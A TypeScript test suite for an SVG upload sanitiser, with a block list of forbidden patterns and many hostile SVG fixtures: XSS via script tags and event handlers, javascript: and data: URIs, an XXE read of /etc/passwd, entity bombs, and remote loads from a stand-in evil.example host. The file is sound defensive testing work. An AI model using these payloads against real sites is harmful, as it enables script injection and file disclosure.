import { gzipSync } from "node:zlib";

import { describe, expect, it } from "vitest";

import {
  inertStyleSheet,
  inertValue,
  isSanitizedSvg,
  MAX_SVG_BYTES,
  sanitizeSvg,
  type SvgRefusal,
} from "../functions/svg-sanitize.function";

/*
 * Hostile SVGs (backlog V10). Pure: no Encore runtime, no database, so this file also runs with a
 * plain `vitest run platform/files/svg-sanitize.test.ts`.
 *
 * Every "kept" case also asserts the three properties the upload path relies on:
 *   1. the output never contains a forbidden construct (FORBIDDEN below), whatever was kept,
 *   2. sanitising the output again gives the same bytes (canonical form),
 *   3. the output is well-formed XML with an <svg> root in the SVG namespace.
 */

const NS = 'xmlns="http://www.w3.org/2000/svg"';
const XL = 'xmlns:xlink="http://www.w3.org/1999/xlink"';
const svg = (inner: string, attrs = 'viewBox="0 0 10 10"') =>
  `<svg ${NS} ${XL} ${attrs}>${inner}</svg>`;
const RECT = '<rect width="10" height="10" fill="#0e7c66"/>';

/** Nothing of this may ever survive, in any letter case. */
const FORBIDDEN = [
  /<script/i,
  /<foreignObject/i,
  /<iframe/i,
  /<object/i,
  /<embed/i,
  /<image/i,
  /<animate/i,
  /<set[\s>/]/i,
  /<a[\s>/]/i,
  /<!DOCTYPE/i,
  /<!ENTITY/i,
  /<\?/,
  /<!--/,
  /<!\[CDATA\[/,
  /\son[a-z]+\s*=/i,
  /javascript:/i,
  /vbscript:/i,
  /data:/i,
  /https?:\/\/(?!www\.w3\.org\/(2000\/svg|1999\/xlink)")/i,
  /file:/i,
  /@import/i,
  /expression\s*\(/i,
  /url\(\s*['"]?[^#'"\s]/i,
  /\\/,
];

function kept(source: string | Buffer): string {
  const r = sanitizeSvg(typeof source === "string" ? Buffer.from(source) : source);
  if (!r.ok) throw new Error(`refused: ${r.reason}`);
  const out = r.svg.toString("utf8");
  for (const f of FORBIDDEN) expect(out, `forbidden ${f}`).not.toMatch(f);
  expect(isSanitizedSvg(r.svg), "canonical (sanitising again changes nothing)").toBe(true);
  expect(out.startsWith(`<svg ${NS} ${XL}`)).toBe(true);
  return out;
}

const refusal = (source: string | Buffer): SvgRefusal | "kept" => {
  const r = sanitizeSvg(typeof source === "string" ? Buffer.from(source) : source);
  return r.ok ? "kept" : r.reason;
};

describe("sanitizeSvg keeps a plain logo", () => {
  it("keeps shapes, gradients, groups and local references", () => {
    const out = kept(
      svg(
        `<defs><linearGradient id="g"><stop offset="0" stop-color="#fff"/><stop offset="1" stop-color="#0e7c66"/></linearGradient>
         <clipPath id="c"><circle cx="5" cy="5" r="5"/></clipPath></defs>
         <g clip-path="url(#c)"><path d="M0 0h10v10H0z" fill="url(#g)"/></g>
         <use xlink:href="#c" x="1"/><use href="#g"/>`,
      ),
    );
    expect(out).toContain('fill="url(#g)"');
    expect(out).toContain('clip-path="url(#c)"');
    expect(out).toContain('<use xlink:href="#c" x="1"/>');
    // SVG 2 `href` is written as `xlink:href`, which every renderer reads.
    expect(out).toContain('<use xlink:href="#g"/>');
  });

  it("keeps an inert style sheet and class names (Illustrator exports)", () => {
    const out = kept(
      svg(`<style>.cls-1{fill:#0e7c66;stroke:none}</style><path class="cls-1" d="M0 0h1v1z"/>`),
    );
    expect(out).toContain("<style>.cls-1{fill:#0e7c66;stroke:none}</style>");
    expect(out).toContain('class="cls-1"');
  });

  it("drops a bare DOCTYPE, the XML declaration, comments and editor namespaces", () => {
    const out = kept(
      `<?xml version="1.0" encoding="UTF-8"?>
       <!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
       <!-- made in a design tool -->
       <svg ${NS} xmlns:inkscape="http://www.inkscape.org/namespaces/inkscape" width="10" height="10" inkscape:version="1.2">
         <metadata><rdf xmlns="http://www.w3.org/1999/02/22-rdf-syntax-ns#"/></metadata>
         <inkscape:grid/>${RECT}
       </svg>`,
    );
    expect(out).toBe(
      `<svg ${NS} ${XL} width="10" height="10"><rect width="10" height="10" fill="#0e7c66"/></svg>`,
    );
  });

  it("accepts a prefixed SVG namespace and writes it unprefixed", () => {
    const out = kept(
      `<s:svg xmlns:s="http://www.w3.org/2000/svg" viewBox="0 0 1 1"><s:rect width="1" height="1"/></s:svg>`,
    );
    expect(out).toBe(`<svg ${NS} ${XL} viewBox="0 0 1 1"><rect width="1" height="1"/></svg>`);
  });

  it("keeps text and escapes it again", () => {
    const out = kept(
      svg(`<text x="1" y="5">Oryx &amp; Sons &lt;FC&gt;</text><title>A &quot;crest&quot;</title>`),
    );
    expect(out).toContain('<text x="1" y="5">Oryx &amp; Sons &lt;FC&gt;</text>');
    expect(out).toContain('<title>A "crest"</title>');
  });

  it("reports what it removed", () => {
    const r = sanitizeSvg(
      Buffer.from(svg(`<script>1</script><rect onclick="x()" width="1" height="1"/>`)),
    );
    expect(r.ok && r.removed).toEqual(["@onclick", "script"]);
  });
});

describe("sanitizeSvg strips what can run", () => {
  it.each([
    ["script element", `<script>alert(1)</script>${RECT}`],
    ["script with CDATA", `<script><![CDATA[alert(1)]]></script>${RECT}`],
    ["script by href", `<script xlink:href="https://evil.example/x.js"/>${RECT}`],
    ["script in upper case", `<SCRIPT>alert(1)</SCRIPT>${RECT}`],
    [
      "script under a prefix bound to SVG",
      `<x:script xmlns:x="http://www.w3.org/2000/svg">alert(1)</x:script>${RECT}`,
    ],
    ["script inside a kept group", `<g><g><script>alert(1)</script></g>${RECT}</g>`],
    [
      "foreignObject with HTML",
      `<foreignObject width="10" height="10"><body xmlns="http://www.w3.org/1999/xhtml"><script>alert(1)</script><img src="x" onerror="alert(1)"/></body></foreignObject>${RECT}`,
    ],
    [
      "XHTML script by namespace",
      `<h:script xmlns:h="http://www.w3.org/1999/xhtml">alert(1)</h:script>${RECT}`,
    ],
    ["iframe", `<iframe src="javascript:alert(1)"/>${RECT}`],
    ["embed and object", `<embed src="x.swf"/><object data="x"/>${RECT}`],
    [
      "animate that rewrites a link",
      `<a xlink:href="#"><animate attributeName="xlink:href" values="javascript:alert(1)"/>${RECT}</a>`,
    ],
    ["set that writes a handler", `<set attributeName="onmouseover" to="alert(1)"/>${RECT}`],
    [
      "animateTransform",
      `<rect width="1" height="1"><animateTransform attributeName="transform" type="rotate" from="0" to="360" dur="1s"/></rect>`,
    ],
    [
      "handler element",
      `<handler xmlns:ev="http://www.w3.org/2001/xml-events" ev:event="load">alert(1)</handler>${RECT}`,
    ],
    [
      "nested svg with onload",
      `<svg ${NS} onload="alert(1)"><rect width="1" height="1"/></svg>${RECT}`,
    ],
    [
      "embedded raster",
      `<image width="10" height="10" xlink:href="data:image/png;base64,iVBORw0KGgo="/>${RECT}`,
    ],
    [
      "embedded svg in an image",
      `<image href="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9ImFsZXJ0KDEpIi8+"/>${RECT}`,
    ],
    [
      "feImage",
      `<filter id="f"><feImage xlink:href="https://evil.example/t.png"/></filter>${RECT}`,
    ],
    ["metadata", `<metadata><x xmlns="urn:x" onload="alert(1)"/></metadata>${RECT}`],
    ["audio and video", `<audio src="https://evil.example/a.mp3"/><video src="x"/>${RECT}`],
    [
      "font-face-uri",
      `<font-face><font-face-src><font-face-uri xlink:href="https://evil.example/f.svg#f"/></font-face-src></font-face>${RECT}`,
    ],
    ["cursor", `<cursor xlink:href="https://evil.example/c.cur"/>${RECT}`],
  ])("drops %s and keeps the drawing", (_name, inner) => {
    const out = kept(svg(inner));
    expect(out).toContain("<rect");
    expect(out).not.toMatch(/alert/);
  });

  it.each([
    ["onload on the root", `<svg ${NS} viewBox="0 0 1 1" onload="alert(1)">${RECT}</svg>`],
    ["onclick", svg(`<rect width="1" height="1" onclick="alert(1)"/>`)],
    [
      "mixed case handler",
      svg(`<rect width="1" height="1" OnClick="alert(1)" ONLOAD="alert(1)"/>`),
    ],
    ["onbegin / onend", svg(`<rect width="1" height="1" onbegin="alert(1)" onend="alert(1)"/>`)],
    [
      "handler under a made-up prefix",
      `<svg ${NS} xmlns:z="urn:z" viewBox="0 0 1 1"><rect width="1" height="1" z:onclick="alert(1)"/></svg>`,
    ],
    [
      "unknown attribute",
      svg(
        `<rect width="1" height="1" formaction="javascript:alert(1)" srcdoc="x" ping="https://evil.example"/>`,
      ),
    ],
  ])("drops %s", (_name, source) => {
    const out = kept(source);
    expect(out).toContain("<rect");
    expect(out).not.toMatch(/alert|evil/);
  });
});

describe("sanitizeSvg strips every address that leaves the document", () => {
  it.each([
    ["use to another host", `<use xlink:href="https://evil.example/sprite.svg#a"/>${RECT}`, "<use"],
    ["use to a local file", `<use href="file:///etc/passwd#x"/>${RECT}`, "<use"],
    ["use to a relative file", `<use href="other.svg#a"/>${RECT}`, "<use"],
    ["use with a javascript address", `<use href="javascript:alert(1)"/>${RECT}`, "<use"],
    [
      "use with a data address",
      `<use href="data:image/svg+xml,&lt;svg id='x'/&gt;#x"/>${RECT}`,
      "<use",
    ],
    ["use with a protocol-relative address", `<use href="//evil.example/a.svg#a"/>${RECT}`, "<use"],
    [
      "textPath to another file",
      `<text><textPath href="x.svg#p">hi</textPath></text>`,
      "<textPath",
    ],
  ])("drops %s", (_name, inner, gone) => {
    const out = kept(svg(inner));
    expect(out).not.toContain(gone);
  });

  it("unwraps a link and keeps what it wraps", () => {
    const out = kept(
      svg(
        `<a xlink:href="https://evil.example" href="javascript:alert(1)" target="_blank">${RECT}</a>`,
      ),
    );
    expect(out).toBe(
      svg(`<g>${RECT}</g>`, 'viewBox="0 0 10 10"').replace(
        `${NS} ${XL} viewBox`,
        `${NS} ${XL} viewBox`,
      ),
    );
  });

  it.each([
    ["fill", `fill="url(https://evil.example/p.svg#g)"`],
    ["fill with quotes", `fill="url('https://evil.example/p.svg#g')"`],
    ["fill with spaces", `fill="url(  https://evil.example/p )"`],
    ["filter", `filter="url(//evil.example/f.svg#f)"`],
    ["mask", `mask="url(file:///etc/passwd)"`],
    ["marker", `marker-end="url(data:image/svg+xml,x)"`],
    ["style attribute", `style="fill:url(https://evil.example/t.gif)"`],
    ["style attribute, background", `style="background:url('https://evil.example/t.gif')"`],
    ["style with an escape", `style="fill:u\\72l(https://evil.example/t)"`],
    ["style with a hex escape for the scheme", `style="fill:url(\\6a avascript:alert(1))"`],
    ["style with expression", `style="width:expression(alert(1))"`],
    ["style with a binding", `style="-moz-binding:url(https://evil.example/x.xml#x)"`],
    ["style with image-set", `style="fill:image-set('https://evil.example/a.png' 1x)"`],
    ["local then remote", `fill="url(#a) url(https://evil.example/b)"`],
    ["a tab inside the scheme", `style="fill:url(java&#9;script:alert(1))"`],
    ["a newline inside url", `style="fill:u&#10;rl(https://evil.example/t)"`],
  ])("drops a %s that names an address", (_name, attr) => {
    const out = kept(svg(`<rect width="10" height="10" ${attr}/>`));
    expect(out).toBe(svg(`<rect width="10" height="10"/>`));
  });

  it.each([
    ["@import", `@import url(https://evil.example/x.css);`],
    ["@import without url", `@import "https://evil.example/x.css";`],
    ["@font-face", `@font-face{font-family:x;src:url(https://evil.example/f.woff)}`],
    ["remote background", `rect{fill:url(https://evil.example/t.gif)}`],
    ["escaped url", `rect{fill:\\75rl(https://evil.example/t.gif)}`],
    ["expression", `rect{width:expression(alert(1))}`],
    [
      "a closing tag in the sheet",
      `rect{fill:red}&lt;/style&gt;&lt;script&gt;alert(1)&lt;/script&gt;`,
    ],
    [
      "a sheet split over CDATA sections",
      `<![CDATA[rect{fill:u]]><![CDATA[rl(https://evil.example/t.gif)}]]>`,
    ],
    ["@namespace", `@namespace url(http://www.w3.org/1999/xhtml);`],
  ])("drops a style sheet with %s", (_name, css) => {
    const out = kept(svg(`<style>${css}</style>${RECT}`));
    expect(out).toBe(svg(RECT));
  });

  it("drops a style element that is not CSS", () => {
    expect(kept(svg(`<style type="text/javascript">alert(1)</style>${RECT}`))).toBe(svg(RECT));
  });

  it("drops the xml-stylesheet instruction (an external style sheet)", () => {
    const out = kept(
      `<?xml-stylesheet href="https://evil.example/x.css" type="text/css"?>${svg(RECT)}`,
    );
    expect(out).toBe(svg(RECT));
  });

  it("drops xml:base, which would re-root every local reference", () => {
    const out = kept(`<svg ${NS} viewBox="0 0 1 1" xml:base="https://evil.example/">${RECT}</svg>`);
    expect(out).toBe(`<svg ${NS} ${XL} viewBox="0 0 1 1">${RECT}</svg>`);
  });
});

describe("sanitizeSvg refuses what cannot be made safe", () => {
  it.each<[string, string | Buffer, SvgRefusal]>([
    [
      "entity definitions (billion laughs)",
      `<!DOCTYPE svg [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;">]><svg ${NS} viewBox="0 0 1 1"><text>&b;</text></svg>`,
      "doctype",
    ],
    [
      "an external entity (local file read)",
      `<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg ${NS} viewBox="0 0 1 1"><text>&xxe;</text></svg>`,
      "doctype",
    ],
    [
      "a parameter entity",
      `<!DOCTYPE svg [<!ENTITY % p SYSTEM "https://evil.example/x.dtd"> %p;]><svg ${NS} viewBox="0 0 1 1">${RECT}</svg>`,
      "doctype",
    ],
    ["an undefined entity", svg(`<text>&xxe;</text>`), "malformed"],
    [
      "an unclosed element",
      `<svg ${NS} viewBox="0 0 1 1"><rect width="1" height="1">`,
      "malformed",
    ],
    ["a duplicated attribute", svg(`<rect width="1" width="2" height="1"/>`), "malformed"],
    ["text before the root", `x${svg(RECT)}`, "malformed"],
    ["two roots", `${svg(RECT)}${svg(RECT)}`, "malformed"],
    ["an empty file", "", "malformed"],
    ["HTML", `<html><body><script>alert(1)</script></body></html>`, "not_svg"],
    [
      "an svg root without the SVG namespace",
      `<svg viewBox="0 0 1 1"><rect width="1" height="1"/></svg>`,
      "not_svg",
    ],
    [
      "an svg root in the XHTML namespace",
      `<svg xmlns="http://www.w3.org/1999/xhtml" viewBox="0 0 1 1"/>`,
      "not_svg",
    ],
    ["a root with no size", `<svg ${NS}>${RECT}</svg>`, "no_size"],
    ["a zero-area viewBox", `<svg ${NS} viewBox="0 0 0 10">${RECT}</svg>`, "no_size"],
    [
      "a percentage size without a viewBox",
      `<svg ${NS} width="100%" height="100%">${RECT}</svg>`,
      "no_size",
    ],
    ["only a script", svg(`<script>alert(1)</script>`), "empty"],
    ["only an embedded raster", svg(`<image href="data:image/png;base64,iVBORw0KGgo="/>`), "empty"],
    ["only definitions", svg(`<defs><linearGradient id="g"/></defs>`), "empty"],
    ["gzip (svgz)", gzipSync(Buffer.from(svg(RECT))), "compressed"],
    ["UTF-16", Buffer.from(`${String.fromCharCode(0xfeff)}${svg(RECT)}`, "utf16le"), "not_utf8"],
    [
      "invalid UTF-8",
      Buffer.concat([Buffer.from(svg(RECT)), Buffer.from([0xc3, 0x28])]),
      "not_utf8",
    ],
    [
      "a declared encoding that is not UTF-8",
      `<?xml version="1.0" encoding="UTF-7"?>${svg(RECT)}`,
      "not_utf8",
    ],
    ["a NUL byte", svg(`<rect width="1" height="1" fill="\u0000"/>`), "malformed"],
  ])("refuses %s", (_name, source, reason) => {
    expect(refusal(source)).toBe(reason);
  });

  it("refuses a file over the size limit", () => {
    const big = svg(`<path d="${"M0 0L1 1".repeat(MAX_SVG_BYTES / 8)}"/>`);
    expect(refusal(big)).toBe("too_large");
  });

  it("refuses too many elements, too deep a tree and a use bomb", () => {
    expect(refusal(svg(RECT.repeat(5_001)))).toBe("too_complex");
    expect(refusal(svg(`${"<g>".repeat(70)}${RECT}${"</g>".repeat(70)}`))).toBe("too_complex");
    expect(refusal(svg(`<g id="a">${RECT}</g>${'<use href="#a"/>'.repeat(501)}`))).toBe(
      "too_complex",
    );
  });

  it("never throws, whatever the bytes", () => {
    const seeds = [svg(RECT), svg(`<style>a{b:c}</style><text>t</text><use href="#x"/>`)];
    let n = 0;
    for (const seed of seeds) {
      const bytes = Buffer.from(seed);
      for (let i = 0; i < bytes.length; i += 1) {
        for (const flip of [0x00, 0x3c, 0x26, 0x22, 0xff]) {
          const mutated = Buffer.from(bytes);
          mutated[i] = flip;
          const r = sanitizeSvg(mutated);
          // A refusal is fine; whatever is kept must still be clean and canonical.
          const out = r.ok ? r.svg.toString("utf8") : "";
          for (const f of FORBIDDEN) expect(out).not.toMatch(f);
          expect(r.ok ? isSanitizedSvg(r.svg) : true).toBe(true);
          n += 1;
        }
      }
    }
    expect(n).toBeGreaterThan(500);
  });
});

describe("value rules", () => {
  it("accepts ordinary presentation values", () => {
    for (const v of [
      "#0e7c66",
      "rgb(1, 2, 3)",
      "url(#g)",
      'url("#g")',
      "translate(1 2) rotate(45)",
      "Inter, sans-serif",
      "M0 0h10v10z",
      "none",
    ])
      expect(inertValue(v), v).toBe(true);
    expect(inertStyleSheet(".a{fill:url(#g);stroke:#000}")).toBe(true);
  });

  it("refuses anything that names an address or hides one", () => {
    for (const v of [
      "url(x.svg#a)",
      "url( 'https://a' )",
      "URL(HTTPS://A)",
      "url(#a)url(b)",
      "java\tscript:alert(1)",
      "JaVaScRiPt:alert(1)",
      "data:text/html,x",
      "\\75 rl(a)",
      "image-set('a' 1x)",
      "expression(1)",
    ])
      expect(inertValue(v), v).toBe(false);
    expect(inertStyleSheet("@media print{a{b:c}}")).toBe(false);
  });
});
